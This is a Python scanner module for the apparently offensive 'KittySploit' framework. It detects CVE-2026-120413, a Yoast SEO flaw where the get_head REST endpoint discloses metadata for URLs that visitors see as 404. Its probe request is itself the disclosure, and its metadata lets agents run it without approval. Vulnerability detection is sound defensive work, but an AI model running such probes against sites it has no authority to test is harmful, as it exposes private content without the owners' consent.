#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Yoast SEO < 28.9 get_head private content disclosure (CVE-2026-120413)."""

from __future__ import annotations

from urllib.parse import quote

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Scanner, Http_client):
    __info__ = {
        "name": "Yoast SEO CVE-2026-120413 get_head disclosure detect",
        "description": (
            "Detects CVE-2026-120413: yoast/v1/get_head returns SEO metadata "
            "for URLs that return 404 to normal visitors."
        ),
        "author": ["KittySploit Team"],
        "severity": "medium",
        "cve": "CVE-2026-120413",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-120413"],
        "tags": ["web", "scanner", "wordpress", "yoast", "cve-2026-120413"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 2,
            "reversible": True,
            "approval_required": False,
            "produces": ["risk_signals"],
        },
    }

    def _root_url(self) -> str:
        target = (getattr(self, "target", None) or "").strip()
        if target.startswith("http"):
            return target.rstrip("/") + "/"
        scheme = "https" if getattr(self, "ssl", True) else "http"
        host = getattr(self, "rhost", "") or "127.0.0.1"
        port = int(getattr(self, "port", 443) or 443)
        default = 443 if scheme == "https" else 80
        if port != default:
            return f"{scheme}://{host}:{port}/"
        return f"{scheme}://{host}/"

    def run(self):
        root = self.http_request("GET", "/", allow_redirects=False)
        if not root or int(root.status_code or 0) != 404:
            return False
        headers_blob = str(root.headers).lower() + (root.text or "").lower()
        if "wp-json" not in headers_blob or "page not found" not in (root.text or "").lower():
            return False
        site = quote(self._root_url(), safe="")
        path = f"/wp-json/yoast/v1/get_head?url={site}"
        r = self.http_request("GET", path, allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            return False
        ct = str(r.headers.get("Content-Type", "")).lower()
        body = r.text or ""
        if "application/json" not in ct:
            return False
        needed = ('"Yoast SEO plugin"', '"status":200', "og_title")
        if not all(n in body for n in needed):
            return False
        if "Page not found" in body:
            return False
        self.set_info(
            severity="medium",
            cve="CVE-2026-120413",
            reason="Yoast get_head disclosed metadata for 404 front page URL",
            confidence="high",
        )
        return True